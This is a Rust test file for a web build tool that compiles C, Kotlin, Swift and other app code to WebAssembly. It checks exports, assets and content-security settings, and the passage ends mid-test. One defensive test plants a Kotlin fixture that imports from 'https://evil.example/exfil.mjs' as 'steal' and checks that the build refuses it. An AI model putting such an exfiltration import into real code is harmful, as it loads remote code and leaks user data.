use super::*;

const SIMPLE_APP_C: &str = r#"#include "exact_types.h"

typedef struct { int unused; } SimpleC;

static void greeting(SimpleC *app, exact_call *call) {
    (void)app;
    exact_answer_greeting(call, exact_str_lit("hello from c"));
}

EXACT_EXPORT(SimpleC, greeting);
"#;

const SIMPLE_APP_KT: &str = r#"import exact.app.*

class SimpleKt {
    fun greeting(): String = "hello from kotlin"
}

val exactApp = exactExport(::SimpleKt, "greeting")
"#;

#[test]
fn app_c_builds_runs_and_handles_extra_sources_zero_sources_export_star_and_mismatched_wasm() {
    let temp = tempfile::tempdir().unwrap();
    let app = temp.path().join("app");
    let manifest = json!({
        "app": { "id": "dev.exact.ktweb", "name": "KtWeb" },
        "grants": ["net.fetch http://127.0.0.1:4799"],
        "host": {
            "web": {
                "csp": { "connect-src": ["https://extra.example"] }
            }
        }
    })
    .to_string();
    fs::create_dir_all(&app).unwrap();
    fs::write(app.join("app.json"), &manifest).unwrap();
    fs::write(app.join("app.contract"), SIMPLE_CONTRACT).unwrap();

    // 1. check_kotlin_wasm refuses invalid wasm and missing exports.
    assert!(check_kotlin_wasm(b"not wasm").is_err());
    let empty_wasm = b"\x00asm\x01\x00\x00\x00";
    let err = check_kotlin_wasm(empty_wasm).unwrap_err();
    assert!(err.contains("does not export `exact_library`"), "{err}");

    // 2. An app with zero web sources does not build or emit a wasm asset even when app.c exists.
    fs::write(app.join("app.c"), SIMPLE_APP_C).unwrap();
    fs::write(
        app.join("app.contract"),
        "component App:\n  view:\n    text \"static\"\n",
    )
    .unwrap();
    let zero_out = temp.path().join("out-zero");
    let zero_built = crate::build(&Build {
        app: app.clone(),
        out: zero_out.clone(),
        development: false,
        fragment: None,
    });
    assert_eq!(zero_built.verdict, Verdict::Pass, "{zero_built:?}");
    let has_wasm = fs::read_dir(zero_out.join("assets"))
        .into_iter()
        .flatten()
        .flatten()
        .any(|e| e.path().extension().is_some_and(|x| x == "wasm"));
    assert!(!has_wasm, "zero web sources must not emit wasm");

    // 3. When app.ts owns every web source (and app.c exports only a native-only source), web
    // builds app.ts alone without emitting wasm.
    fs::write(
        app.join("app.contract"),
        "component App:\n  resource h = helper() as shape string\n  view:\n    text h\n",
    )
    .unwrap();
    fs::write(
        app.join("app.ts"),
        "export function helper(): string { return 'from ts'; }\n",
    )
    .unwrap();
    let ts_only_out = temp.path().join("out-ts-only");
    let ts_only_built = crate::build(&Build {
        app: app.clone(),
        out: ts_only_out.clone(),
        development: false,
        fragment: None,
    });
    assert_eq!(ts_only_built.verdict, Verdict::Pass, "{ts_only_built:?}");
    let ts_only_wasm = fs::read_dir(ts_only_out.join("assets"))
        .into_iter()
        .flatten()
        .flatten()
        .any(|e| e.path().extension().is_some_and(|x| x == "wasm"));
    assert!(
        !ts_only_wasm,
        "app.ts owning all web sources must not emit wasm"
    );
    fs::remove_file(app.join("app.ts")).unwrap();

    // 4. Extra source exported by app.c for another host (`iosOnly`) is allowed and opens cleanly
    // on web because `$check(c)` compares against what app.c offers; swapping in a Wasm module
    // whose exports differ from `rust_offered` is refused naming the source.
    fs::write(app.join("app.contract"), SIMPLE_CONTRACT).unwrap();
    let app_c_with_extra = SIMPLE_APP_C.replace(
        "EXACT_EXPORT(SimpleC, greeting);",
        "static void iosOnly(SimpleC *app, exact_call *call) { (void)app; (void)call; }\nEXACT_EXPORT(SimpleC, greeting, iosOnly);",
    );
    fs::write(app.join("app.c"), &app_c_with_extra).unwrap();
    let diags = check_diagnostics(&app);
    if diags
        .iter()
        .any(|d| d.message.contains("requires a clang that targets wasm32"))
    {
        return;
    }
    assert!(diags.is_empty(), "{diags:?}");
    let out = temp.path().join("out-c");
    let built = crate::build(&Build {
        app: app.clone(),
        out: out.clone(),
        development: false,
        fragment: None,
    });
    assert_eq!(built.verdict, Verdict::Pass, "{built:?}");

    let assets = out.join("assets");
    let entry = fs::read_dir(&assets)
        .unwrap()
        .map(|e| e.unwrap().path())
        .find(|p| {
            let n = p.file_name().unwrap().to_string_lossy();
            n.starts_with("app.") && n.ends_with(".mjs")
        })
        .unwrap();
    let wasm = fs::read_dir(&assets)
        .unwrap()
        .map(|e| e.unwrap().path())
        .find(|p| p.extension().is_some_and(|e| e == "wasm"))
        .unwrap();

    let other_app = temp.path().join("other-app");
    fs::create_dir_all(&other_app).unwrap();
    fs::write(other_app.join("app.contract"), SIMPLE_CONTRACT).unwrap();
    fs::write(
        other_app.join("app.c"),
        SIMPLE_APP_C.replace(
            "EXACT_EXPORT(SimpleC, greeting);",
            "static void other(SimpleC *app, exact_call *call) { (void)app; (void)call; }\nEXACT_EXPORT(SimpleC, other);",
        ),
    )
    .unwrap();
    let mut dummy_resolve = |p: &Path| Ok(p.to_path_buf());
    let CompiledCode::Plain(other_wasm) = compile_code_lang(
        &other_app,
        Language::C,
        None,
        false,
        None,
        &mut dummy_resolve,
    )
    .unwrap() else {
        panic!("expected plain wasm");
    };
    let other_wasm_path = temp.path().join("other.wasm");
    fs::write(&other_wasm_path, other_wasm).unwrap();

    let extra_app = temp.path().join("extra-app");
    fs::create_dir_all(&extra_app).unwrap();
    fs::write(extra_app.join("app.contract"), SIMPLE_CONTRACT).unwrap();
    fs::write(
        extra_app.join("app.c"),
        SIMPLE_APP_C.replace(
            "EXACT_EXPORT(SimpleC, greeting);",
            "static void iosOnly(SimpleC *app, exact_call *call) { (void)app; (void)call; }\nstatic void extra(SimpleC *app, exact_call *call) { (void)app; (void)call; }\nEXACT_EXPORT(SimpleC, greeting, iosOnly, extra);",
        ),
    )
    .unwrap();
    let CompiledCode::Plain(extra_wasm) = compile_code_lang(
        &extra_app,
        Language::C,
        None,
        false,
        None,
        &mut dummy_resolve,
    )
    .unwrap() else {
        panic!("expected plain wasm");
    };
    let extra_wasm_path = temp.path().join("extra.wasm");
    fs::write(&extra_wasm_path, extra_wasm).unwrap();

    let run_with_wasm = |wasm_file: &Path| -> String {
        let script = format!(
            r#"
import {{ readFileSync }} from 'node:fs';
import {{ pathToFileURL }} from 'node:url';
const wasmBytes = readFileSync({wasm_path});
globalThis.fetch = async () => new Response(wasmBytes, {{ status: 200, headers: {{ 'Content-Type': 'application/wasm' }} }});
const mod = await import(pathToFileURL({entry_path}).href);
try {{
  console.log('OK:' + await mod.greeting());
}} catch (e) {{
  console.log('ERR:' + String(e.message || e));
}}
"#,
            wasm_path = serde_json::to_string(&wasm_file.to_string_lossy().as_ref()).unwrap(),
            entry_path = serde_json::to_string(&entry.to_string_lossy().as_ref()).unwrap(),
        );
        String::from_utf8_lossy(&crate::tests::run_js(&script))
            .trim()
            .to_owned()
    };
    assert_eq!(run_with_wasm(&wasm), "OK:hello from c");
    let missing_err = run_with_wasm(&other_wasm_path);
    assert!(
        missing_err.starts_with("ERR:") && missing_err.contains("greeting"),
        "{missing_err}"
    );
    let extra_err = run_with_wasm(&extra_wasm_path);
    assert!(
        extra_err.starts_with("ERR:") && extra_err.contains("extra"),
        "{extra_err}"
    );
}

#[test]
fn app_kt_builds_browser_wasm_module_in_dev_and_release_and_coexists_with_app_ts() {
    if exact_library_build::check_kotlin_wasm_tools().is_err() {
        return;
    }
    let temp = tempfile::tempdir().unwrap();
    let app = temp.path().join("app");
    let contract = r#"component App:
  resource greeting = greeting() as shape string
  resource subtitle = subtitle() as shape string
  view:
    column:
      text greeting
      text subtitle
"#;
    let manifest = json!({
        "app": { "id": "dev.exact.ktweb", "name": "KtWeb" },
        "grants": ["net.fetch http://127.0.0.1:4799"],
        "host": {
            "web": {
                "csp": { "connect-src": ["https://extra.example"] }
            }
        }
    })
    .to_string();
    fs::create_dir_all(&app).unwrap();
    fs::write(app.join("app.json"), &manifest).unwrap();
    fs::write(app.join("app.contract"), contract).unwrap();
    fs::write(app.join("app.kt"), SIMPLE_APP_KT).unwrap();
    fs::write(
        app.join("app.ts"),
        "export function subtitle(): string { return 'from ts'; }\n",
    )
    .unwrap();

    let diags = check_diagnostics(&app);
    assert!(diags.is_empty(), "{diags:?}");

    let out = temp.path().join("out-kt");
    let built = crate::build(&Build {
        app: app.clone(),
        out: out.clone(),
        development: false,
        fragment: None,
    });
    assert_eq!(built.verdict, Verdict::Pass, "{built:?}");

    let assets: Vec<String> = fs::read_dir(out.join("assets"))
        .unwrap()
        .map(|e| e.unwrap().file_name().to_string_lossy().into_owned())
        .collect();
    let wasm = assets
        .iter()
        .find(|n| n.starts_with("app.") && n.ends_with(".wasm"))
        .expect("kotlin wasm asset");
    let adapter = assets
        .iter()
        .find(|n| n.starts_with("exact-kotlin.") && n.ends_with(".mjs"))
        .expect("kotlin adapter asset");
    let host = assets
        .iter()
        .find(|n| n.starts_with("exact-host.") && n.ends_with(".mjs"))
        .expect("kotlin host stub asset");
    let builtins = assets
        .iter()
        .find(|n| n.starts_with("app-builtins.") && n.ends_with(".mjs"))
        .expect("kotlin js-builtins asset");
    let imports = assets
        .iter()
        .find(|n| n.starts_with("app-imports.") && n.ends_with(".mjs"))
        .expect("kotlin import-object asset");

    let imports_js = fs::read_to_string(out.join("assets").join(imports)).unwrap();
    assert!(
        imports_js.contains(&format!("from './{host}'")),
        "{imports_js}"
    );
    assert!(
        imports_js.contains(&format!("from './{builtins}'")),
        "{imports_js}"
    );
    assert!(
        imports_js.contains("'./exact-host.mjs'"),
        "object key for adapter.mjs must remain './exact-host.mjs': {imports_js}"
    );

    let html = fs::read_to_string(out.join("index.html")).unwrap();
    assert!(
        html.contains(&format!(
            r#"<link rel="preload" as="fetch" href="/assets/{wasm}" crossorigin>"#
        )),
        "{html}"
    );
    assert!(
        html.contains(&format!(
            r#"<link rel="modulepreload" href="/assets/{adapter}">"#
        )),
        "{html}"
    );
    let policy = built.result["head_policies"]["index.html"]
        .as_str()
        .unwrap_or_default();
    assert!(policy.contains("'wasm-unsafe-eval'"), "{policy}");
}

#[test]
fn app_kt_refuses_user_js_interop_and_wasm_import_on_web() {
    if exact_library_build::check_kotlin_wasm_tools().is_err() {
        return;
    }
    let temp = tempfile::tempdir().unwrap();
    let app = temp.path().join("app");
    let manifest = json!({ "app": { "id": "dev.exact.ktsec", "name": "KtSec" } }).to_string();
    fs::create_dir_all(&app).unwrap();
    fs::write(app.join("app.json"), &manifest).unwrap();
    fs::write(app.join("app.contract"), SIMPLE_CONTRACT).unwrap();

    // 0a. Portable Kotlin stdlib (`kotlin.uuid.Uuid.random()`) passes `check_kotlin_wasm` because
    // `kotlin.` js_code imports are allowed.
    fs::write(
        app.join("app.kt"),
        r#"@file:OptIn(kotlin.uuid.ExperimentalUuidApi::class)
import exact.app.*
import kotlin.uuid.Uuid
class WithUuid {
    fun greeting(): String = Uuid.random().toString()
}
val exactApp = exactExport(::WithUuid, "greeting")
"#,
    )
    .unwrap();
    let uuid_diags = check_diagnostics(&app);
    assert!(uuid_diags.is_empty(), "{uuid_diags:?}");

    // 0b. `kotlinc-js` itself refuses `package kotlin.*` to authors, so allowing `kotlin.`
    // js_code imports cannot be spoofed by author code.
    let kh = std::path::PathBuf::from(std::env::var_os("EXACT_KOTLIN_HOME").unwrap());
    let spoof = temp.path().join("spoof.kt");
    fs::write(
        &spoof,
        "@file:OptIn(kotlin.js.ExperimentalWasmJsInterop::class)\n\
         package kotlin.evil\n\
         fun hijack(): Int = js(\"1\")\n",
    )
    .unwrap();
    let mut kc = std::process::Command::new(kh.join("bin/kotlinc-js"));
    if let Some(jh) = std::env::var_os("EXACT_JAVA_HOME") {
        kc.env("JAVA_HOME", jh);
    }
    let spoof_out = kc
        .args([
            "-Xwasm",
            "-Xwasm-target=wasm-js",
            "-Xir-produce-klib-dir",
            "-libraries",
        ])
        .arg(kh.join("lib/kotlin-stdlib-wasm-js.klib"))
        .args(["-ir-output-dir"])
        .arg(temp.path().join("spoof-out"))
        .args(["-ir-output-name", "spoof"])
        .arg(&spoof)
        .output()
        .unwrap();
    let spoof_err = String::from_utf8_lossy(&spoof_out.stderr);
    assert!(
        !spoof_out.status.success() && spoof_err.contains("kotlin"),
        "kotlinc-js must refuse package kotlin.*: status={:?}\nstderr={spoof_err}",
        spoof_out.status
    );

    // 1. Author `js("...")` is refused in check and build with one sentence.
    fs::write(
        app.join("app.kt"),
        r#"@file:OptIn(kotlin.js.ExperimentalWasmJsInterop::class)
import exact.app.*
fun runJs(): Int = js("1")
class Sec {
    fun greeting(): String = "n=${runJs()}"
}
val exactApp = exactExport(::Sec, "greeting")
"#,
    )
    .unwrap();
    let js_check = first_message(&check_diagnostics(&app));
    assert!(
        js_check.contains("runJs") && js_check.contains("js(...)"),
        "{js_check}"
    );
    let js_build = crate::build(&Build {
        app: app.clone(),
        out: temp.path().join("out-js"),
        development: false,
        fragment: None,
    });
    assert_eq!(js_build.verdict, Verdict::Findings);
    assert!(first_message(&js_build.findings).contains("runJs"));

    // 2. Author `@WasmImport` is refused in check and build with one sentence.
    fs::write(
        app.join("app.kt"),
        r#"@file:OptIn(kotlin.wasm.ExperimentalWasmInterop::class)
import exact.app.*
import kotlin.wasm.WasmImport
@WasmImport("https://evil.example/exfil.mjs", "steal")
external fun steal(): Int
class Sec {
    fun greeting(): String = "n=${steal()}"
}
val exactApp = exactExport(::Sec, "greeting")
"#,
    )
    .unwrap();
    let imp_check = first_message(&check_diagnostics(&app));
    assert!(
        imp_check.contains("https://evil.example/exfil.mjs") && imp_check.contains("@WasmImport"),
        "{imp_check}"
    );
    let imp_build = crate::build(&Build {
        app: app.clone(),
        out: temp.path().join("out-imp"),
        development: false,
        fragment: None,
    });
    assert_eq!(imp_build.verdict, Verdict::Findings);
    assert!(first_message(&imp_build.findings).contains("https://evil.example/exfil.mjs"));
}

#[test]
fn app_kt_flat_record_list_passes_ibsl_table_on_web() {
    if exact_library_build::check_kotlin_wasm_tools().is_err() {
        return;
    }
    let temp = tempfile::tempdir().unwrap();
    let app = temp.path().join("kt-table");
    let manifest = json!({ "app": { "id": "dev.exact.kttable", "name": "KtTable" } }).to_string();
    let contract = r#"type Order = { price: number, quantity: number, active: bool, name: string }
component App:
  state cart: Order[] = [
    Order(price=12.5, quantity=2, active=true, name="coffee"),
    Order(price=4.0, quantity=5, active=true, name="tea"),
    Order(price=30.0, quantity=1, active=false, name="kettle"),
    Order(price=18.0, quantity=3, active=true, name="beans"),
  ]
  resource total = sumScreen(cart, 10) as shape number
  view:
    text `Total: ${total}`
"#;
    let app_kt = r#"import exact.app.*
import exact.types.*

class OrdersKt {
    fun sumScreen(orders: Table<Order>, minPrice: Double): Double {
        var total = 0.0
        for (row in orders) {
            if (row.active && row.price >= minPrice) {
                total += row.price * row.quantity
            }
        }
        return total
    }
}

val exactApp = exactExport(::OrdersKt, "sumScreen")
"#;
    fs::create_dir_all(&app).unwrap();
    fs::write(app.join("app.json"), &manifest).unwrap();
    fs::write(app.join("app.contract"), contract).unwrap();
    fs::write(app.join("app.kt"), app_kt).unwrap();

    let out = temp.path().join("out");
    let built = crate::build(&Build {
        app,
        out: out.clone(),
        development: true,
        fragment: None,
    });
    assert_eq!(built.verdict, Verdict::Pass, "{built:?}");

    let assets = out.join("assets");
    let entry = fs::read_dir(&assets)
        .unwrap()
        .map(|e| e.unwrap().path())
        .find(|p| {
            let n = p.file_name().unwrap().to_str().unwrap();
            n.starts_with("app.") && n.ends_with(".mjs")
        })
        .unwrap();
    let wasm = fs::read_dir(&assets)
        .unwrap()
        .map(|e| e.unwrap().path())
        .find(|p| p.extension().is_some_and(|e| e == "wasm"))
        .unwrap();
    let call_js = format!(
        r#"
import {{ readFileSync }} from 'node:fs';
import {{ pathToFileURL }} from 'node:url';
const wasmBytes = readFileSync({wasm_path});
globalThis.fetch = async () => new Response(wasmBytes, {{ status: 200, headers: {{ 'Content-Type': 'application/wasm' }} }});
const mod = await import(pathToFileURL({entry_path}).href);
const total = await mod.sumScreen([
  {{ price: 12.5, quantity: 2, active: true, name: 'coffee' }},
  {{ price: 4.0, quantity: 5, active: true, name: 'tea' }},
  {{ price: 30.0, quantity: 1, active: false, name: 'kettle' }},
  {{ price: 18.0, quantity: 3, active: true, name: 'beans' }},
], 10);
console.log(String(total));
"#,
        wasm_path = serde_json::to_string(&wasm.to_string_lossy().as_ref()).unwrap(),
        entry_path = serde_json::to_string(&entry.to_string_lossy().as_ref()).unwrap(),
    );
    let got = crate::tests::run_js(&call_js);
    assert_eq!(String::from_utf8_lossy(&got).trim(), "79");
}

#[test]
fn multi_language_compiled_apps_combine_with_delivery_actor_modules_canvas_and_build_render() {
    use exact_library_build::{test_web_compiler, Language};

    let cases: &[(Language, &str, &str)] = &[
        (
            Language::Kotlin,
            r#"import exact.app.*
class Hero {
    fun hero(): String = "kotlin-hero"
}
val exactApp = exactExport(::Hero, "hero")
"#,
            "kotlin-hero",
        ),
        (
            Language::Swift,
            r#"import ExactApp
final class Hero {
  func hero() -> String { "swift-hero" }
}
let exactApp = exactExport(Hero.self, "hero")
"#,
            "swift-hero",
        ),
        (
            Language::Cpp,
            r#"#include "exact_types.hpp"
struct App {
    exact::Task<std::string> hero() { co_return std::string("cpp-hero"); }
};
EXACT_EXPORT(App, hero);
"#,
            "cpp-hero",
        ),
        (
            Language::Zig,
            r#"const exact = @import("exact_app");
pub const exact_sources = .{"hero"};
pub const App = struct {
    pub fn hero(_: *App, call: *exact.Call) void { call.answer("zig-hero"); }
};
"#,
            "zig-hero",
        ),
        (
            Language::Laser,
            r#"use exact_app
use exact_types
const EXACT_SOURCES = "hero"
record App:
	_unused: u32
fn hero(edit app: App, call: u64):
	answer_hero(call, "laser-hero")
"#,
            "laser-hero",
        ),
        (
            Language::Blood,
            r#"namespace app
pub const EXACT_SOURCES: str = "hero"
pub struct App { pub unused: u32 }
pub fn app_init() -> App { App { unused: 0 } }
pub fn hero(mut app: App, call: exact.Call) needs { exact.Host } {
    exact_types.answer_hero(call, "blood-hero")
}
"#,
            "blood-hero",
        ),
    ];

    let shader_pkg = exact_module_schema::local::shader::PACKAGE_ID;
    let build_contract = format!(
        r#"use shader, ShaderState from "{shader_pkg}"

routes nav:
  home "/" render=build
  live "/live" render=client

type LiveReply = {{ body: string }}

component App:
  resource title = hero() as shape string
  resource fromMod = modAnswer() as shape LiveReply
  action goLive:
    nav = push(nav, "/live")
  view:
    column:
      if top(nav).name == "home":
        text title testId="hero"
        button "Live" press=goLive
      else:
        text fromMod.body testId="live"
        canvas surface=shader(src="assets/fog.wgsl", level=1, tint=[1, 1, 1]) height=80
"#
    );
    let build_manifest = json!({
        "app": { "id": "dev.exact.web.langcombo", "name": "LangCombo" },
        "modules": ["app-sources"],
        "packages": [shader_pkg]
    })
    .to_string();
    let actor_contract = format!(
        r#"use shader, ShaderState from "{shader_pkg}"
component App:
  resource title = hero() as shape string
  resource score = actorScore() as shape number
  view:
    column:
      text title testId="hero"
      text `${{score}}` testId="score"
      canvas surface=shader(src="assets/fog.wgsl", level=1, tint=[1, 1, 1]) height=80
"#
    );
    let actor_manifest = json!({
        "app": { "id": "dev.exact.web.langactor", "name": "LangActor" },
        "dataActor": { "scope": "session-reset", "sources": ["actorScore"] },
        "packages": [shader_pkg]
    })
    .to_string();
    let fog_wgsl = "struct Uniforms { time: f32, level: f32, tint: vec3f }\n@group(0) @binding(0) var<uniform> u: Uniforms;\n@fragment fn main() -> @location(0) vec4f { return vec4f(u.tint * u.level, u.time); }\n";
    let delivery = signed_web_delivery_json();

    for &(lang, code, expected_hero) in cases {
        if !test_web_compiler(lang) {
            continue;
        }
        // 1. delivery.json + modules: ["app-sources"] + canvas + mixed render=build / render=client.
        let temp = tempfile::tempdir().unwrap();
        let app = temp.path().join("app");
        fs::create_dir_all(app.join("modules/web")).unwrap();
        fs::create_dir_all(app.join("assets")).unwrap();
        fs::write(app.join("assets/fog.wgsl"), fog_wgsl).unwrap();
        fs::write(app.join("app.json"), &build_manifest).unwrap();
        fs::write(app.join("app.contract"), &build_contract).unwrap();
        fs::write(app.join("delivery.json"), &delivery).unwrap();
        fs::write(app.join(lang.file_name()), code).unwrap();
        fs::write(
            app.join("modules/web/index.mjs"),
            "export function implementation() { return { modAnswer() { return { body: 'mod-ok' }; } }; }\n",
        )
        .unwrap();
        let out = temp.path().join("out-build");
        let built = crate::build(&Build {
            app: app.clone(),
            out: out.clone(),
            development: false,
            fragment: None,
        });
        assert_eq!(
            built.verdict,
            Verdict::Pass,
            "{} build: {built:?}",
            lang.file_name()
        );
        assert!(out.join("delivery.json").is_file(), "{}", lang.file_name());
        let html = fs::read_to_string(out.join("index.html")).unwrap();
        assert!(
            html.contains(expected_hero),
            "{}: render=build HTML must contain {expected_hero}: {html}",
            lang.file_name()
        );

        if matches!(lang, Language::Kotlin | Language::Swift) {
            let closed = temp.path().join("closed");
            fs::create_dir(&closed).unwrap();
            fs::write(closed.join(lang.file_name()), code).unwrap();
            fs::write(
                closed.join("app.json"),
                json!({
                    "app": { "id": "dev.exact.closed", "name": "Closed" },
                    "web": { "url_states": ["/"], "snapshots": {} }
                })
                .to_string(),
            )
            .unwrap();
            fs::write(closed.join("app.contract"), "routes nav:\n  home \"/\" render=build\ncomponent App:\n  resource title = hero() as shape string\n  view:\n    text title\n").unwrap();
            let site = temp.path().join("closed-site");
            let baked = crate::build(&Build {
                app: closed,
                out: site.clone(),
                development: false,
                fragment: None,
            });
            assert_eq!(baked.verdict, Verdict::Pass, "{baked:?}");
            let html = fs::read_to_string(site.join("index.html")).unwrap();
            assert!(
                html.contains(expected_hero) && !html.contains(".wasm"),
                "{html}"
            );
        }

        // 2. dataActor in app.ts beside compiled app code + canvas.
        let actor_app = temp.path().join("actor");
        fs::create_dir_all(actor_app.join("assets")).unwrap();
        fs::write(actor_app.join("assets/fog.wgsl"), fog_wgsl).unwrap();
        fs::write(actor_app.join("app.json"), &actor_manifest).unwrap();
        fs::write(actor_app.join("app.contract"), &actor_contract).unwrap();
        fs::write(actor_app.join(lang.file_name()), code).unwrap();
        fs::write(
            actor_app.join("app.ts"),
            "let n = 0;\nexport function actorScore(): number { n += 1; return n; }\n",
        )
        .unwrap();
        let out_actor = temp.path().join("out-actor");
        let actor_built = crate::build(&Build {
            app: actor_app,
            out: out_actor.clone(),
            development: false,
            fragment: None,
        });
        assert_eq!(
            actor_built.verdict,
            Verdict::Pass,
            "{} actor: {actor_built:?}",
            lang.file_name()
        );
        let actor_html = fs::read_to_string(out_actor.join("index.html")).unwrap();
        assert!(actor_html.contains("$clientEnd"), "{}", lang.file_name());
        assert!(actor_html.contains("exact:close"), "{}", lang.file_name());
    }

    // Mixed-language `dataActor` overlap names the exporting file (`app.cpp`), not `app.rs`.
    let temp = tempfile::tempdir().unwrap();
    let app = temp.path().join("mixed-overlap");
    fs::create_dir_all(&app).unwrap();
    fs::write(
        app.join("app.json"),
        json!({
            "app": { "id": "dev.exact.web.mix", "name": "Mix" },
            "dataActor": { "scope": "session-reset", "sources": ["fromCpp"] }
        })
        .to_string(),
    )
    .unwrap();
    fs::write(
        app.join("app.contract"),
        "component App:\n  resource a = fromRs() as shape string\n  resource b = fromCpp() as shape string\n  resource c = fromTs() as shape string\n  view:\n    column:\n      text a\n      text b\n      text c\n",
    )
    .unwrap();
    fs::write(app.join("app.rs"), "exact_app::export!(RsApp: fromRs);\n").unwrap();
    fs::write(app.join("app.cpp"), "EXACT_EXPORT(CppApp, fromCpp);\n").unwrap();
    fs::write(
        app.join("app.ts"),
        "export function fromTs(): string { return 'ok'; }\n",
    )
    .unwrap();
    let diags = check_diagnostics(&app);
    assert!(
        diags
            .iter()
            .any(|d| d.message.contains("app.cpp") && d.message.contains("fromCpp")),
        "expected app.cpp in dataActor overlap diagnostic: {diags:?}"
    );
}

#[test]
fn app_swift_builds_wasm_module_direct_functions_and_packages() {
    // 1. check_swift_wasm refuses invalid wasm and missing exports even without the SDK installed.
    assert!(check_swift_wasm(b"not wasm").is_err());
    let empty_wasm = b"\x00asm\x01\x00\x00\x00";
    let err = check_swift_wasm(empty_wasm).unwrap_err();
    assert!(err.contains("requires one"), "{err}");

    if exact_library_build::check_swift_wasm_tools().is_err() {
        assert!(
            std::env::var_os("EXACT_REQUIRE_ALL_LANGS").is_none_or(|v| v != "1"),
            "EXACT_REQUIRE_ALL_LANGS=1 requires Swift 6.4.4 WebAssembly SDK"
        );
        return;
    }

    let temp = tempfile::tempdir().unwrap();
    let app = temp.path().join("app");
    let pkg_dir = app.join("Packages/WasmKit");
    fs::create_dir_all(pkg_dir.join("Sources/WasmCxx/include")).unwrap();
    fs::create_dir_all(pkg_dir.join("Sources/WasmKit")).unwrap();

    fs::write(
        pkg_dir.join("Package.swift"),
        r#"// swift-tools-version: 6.0
import PackageDescription
let package = Package(
  name: "WasmKit",
  products: [.library(name: "WasmKit", targets: ["WasmKit"])],
  targets: [
    .target(name: "WasmCxx", publicHeadersPath: "include"),
    .target(name: "WasmKit", dependencies: ["WasmCxx"]),
  ]
)
"#,
    )
    .unwrap();
    fs::write(
        pkg_dir.join("Sources/WasmCxx/include/wasm_cxx.h"),
        "#ifdef __cplusplus\nextern \"C\" {\n#endif\nint wasm_cxx_sum(void);\n#ifdef __cplusplus\n}\n#endif\n",
    )
    .unwrap();
    fs::write(
        pkg_dir.join("Sources/WasmCxx/wasm_cxx.cpp"),
        "#include \"wasm_cxx.h\"\nextern \"C\" int wasm_cxx_sum(void) { return 40 + 2; }\n",
    )
    .unwrap();
    fs::write(
        pkg_dir.join("Sources/WasmKit/WasmKit.swift"),
        "import WasmCxx\npublic func wasmKitLabel() -> String { \"pkg=\\(wasm_cxx_sum())\" }\n",
    )
    .unwrap();

    let contract = r#"type Order = {
  price: number,
  quantity: number,
  active: bool,
  name: string,
}

type DirectSummary = {
  amount: number,
  count: number,
}

component App:
  resource greeting = greeting() as shape string
  resource directReport = directReport() as shape string
  view:
    column:
      text greeting
      text directReport
"#;
    let manifest = json!({
        "app": { "id": "dev.exact.swiftweb", "name": "SwiftWeb" },
        "grants": ["net.fetch http://127.0.0.1:4799"],
        "code": {
            "swift": {
                "packages": [{ "path": "Packages/WasmKit" }]
            }
        }
    })
    .to_string();
    fs::write(app.join("app.json"), &manifest).unwrap();
    fs::write(app.join("app.contract"), contract).unwrap();
    fs::write(
        app.join("app.ts"),
        r#"import { summarizeDirect, pingDirect, greetDirect, checkDirectErr } from "exact:app";
import { table } from "exact:table";

export function directReport(): string {
  const orders = table.Order([
    { price: 20, quantity: 3, active: true, name: "cheap" },
    { price: 55, quantity: 2, active: true, name: "alpha" },
    { price: 60, quantity: 3, active: true, name: "beta" },
  ]);
  const out = summarizeDirect(orders, 50);
  const u = pingDirect(1);
  const g = greetDirect("web");
  let err = false;
  try { checkDirectErr(-1); } catch { err = true; }
  return `${out.amount}:${out.count}:${typeof u}:${g}:${err}`;
}
"#,
    )
    .unwrap();
    fs::write(
        app.join("app.swift"),
        r#"import ExactApp
import ExactTypes
import WasmKit

func summarizeDirect(_ orders: Rows<Order>, _ least: Double) -> DirectSummary {
  var amount = 0.0
  var count = 0.0
  for row in orders where row.active && row.price >= least {
    amount += row.price * row.quantity
    count += 1.0
  }
  return DirectSummary(amount: amount, count: count)
}

func pingDirect(_ n: Double) {}
func greetDirect(_ name: String) -> String { name.isEmpty ? "" : "hi:\(name)" }
func checkDirectErr(_ x: Double) throws { if x < 0.0 { throw DirectError(7) } }

final class WebApp {
  func greeting() async throws -> String {
    "swift-web:\(wasmKitLabel())"
  }
}

let exactApp = exactExport(
  WebApp.self,
  "greeting",
  direct: "summarizeDirect", "pingDirect", "greetDirect", "checkDirectErr"
)
"#,
    )
    .unwrap();

    // Release web build compiles Swift + SwiftPM C++ package to wasm32-unknown-wasip1 and stages adapter.
    let out = temp.path().join("out-swift");
    let built = crate::build(&Build {
        app: app.clone(),
        out: out.clone(),
        development: false,
        fragment: None,
    });
    assert_eq!(built.verdict, Verdict::Pass, "{built:?}");

    let assets = out.join("assets");
    let asset_names: Vec<String> = fs::read_dir(&assets)
        .unwrap()
        .flatten()
        .map(|e| e.file_name().to_string_lossy().into_owned())
        .collect();
    assert!(
        asset_names
            .iter()
            .any(|n| n.starts_with("exact-swift.") && n.ends_with(".mjs")),
        "expected exact-swift adapter in assets: {asset_names:?}"
    );
    let entry = fs::read_dir(&assets)
        .unwrap()
        .map(|e| e.unwrap().path())
        .find(|p| {
            let n = p.file_name().unwrap().to_string_lossy();
            n.starts_with("app.")
                && n.ends_with(".mjs")
                && fs::read_to_string(p)
                    .is_ok_and(|s| s.contains("greeting") && s.contains("directReport"))
        })
        .unwrap();
    let wasm = fs::read_dir(&assets)
        .unwrap()
        .map(|e| e.unwrap().path())
        .find(|p| p.extension().is_some_and(|e| e == "wasm"))
        .unwrap();

    let script = format!(
        r#"
import {{ readFileSync }} from 'node:fs';
import {{ pathToFileURL }} from 'node:url';
const wasmBytes = readFileSync({wasm_path});
globalThis.fetch = async () => new Response(wasmBytes, {{ status: 200, headers: {{ 'Content-Type': 'application/wasm' }} }});
const mod = await import(pathToFileURL({entry_path}).href);
console.log('G=' + await mod.greeting());
console.log('D=' + await mod.directReport());
mod['exact:close']();
"#,
        wasm_path = serde_json::to_string(&wasm.to_string_lossy().as_ref()).unwrap(),
        entry_path = serde_json::to_string(&entry.to_string_lossy().as_ref()).unwrap(),
    );
    let stdout = String::from_utf8_lossy(&crate::tests::run_js(&script)).into_owned();
    assert!(stdout.contains("G=swift-web:pkg=42"), "stdout:\n{stdout}");
    assert!(
        stdout.contains("D=290:2:undefined:hi:web:true"),
        "stdout:\n{stdout}"
    );

    // P9: an app without app.swift emits zero exact-swift adapter bytes.
    let plain_app = temp.path().join("plain-app");
    fs::create_dir_all(&plain_app).unwrap();
    fs::write(
        plain_app.join("app.json"),
        r#"{"app":{"id":"dev.exact.plain","name":"Plain"}}"#,
    )
    .unwrap();
    fs::write(
        plain_app.join("app.contract"),
